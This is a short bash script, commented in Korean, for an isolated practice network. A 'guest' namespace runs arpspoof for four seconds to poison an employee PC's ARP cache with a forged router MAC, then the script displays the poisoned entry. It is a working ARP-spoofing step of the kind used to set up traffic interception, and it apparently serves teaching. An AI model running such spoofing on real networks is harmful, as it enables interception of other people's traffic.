#!/bin/bash
# 회의실 기기(guest)가 직원 PC에게 라우터의 IP에 자기 MAC을 넣은 위조 ARP 응답을 4초 동안 보낸다.
# 이 실습 네트워크 안에서만 쓴다. usage: ./spoof.sh
./on.sh pc ping -c 1 -W 1 172.16.20.254 >/dev/null   # 비교할 라우터 항목을 PC의 ARP 캐시에 먼저 만든다
sudo timeout 4 ip netns exec guest arpspoof -i eth0 -t 172.16.20.30 172.16.20.254 >/dev/null 2>&1 &
sleep 3; echo "위조 응답을 보내는 중: PC의 ARP 캐시에 있는 라우터의 MAC"
./on.sh pc ip neigh show 172.16.20.254 | cut -d' ' -f1-5; wait
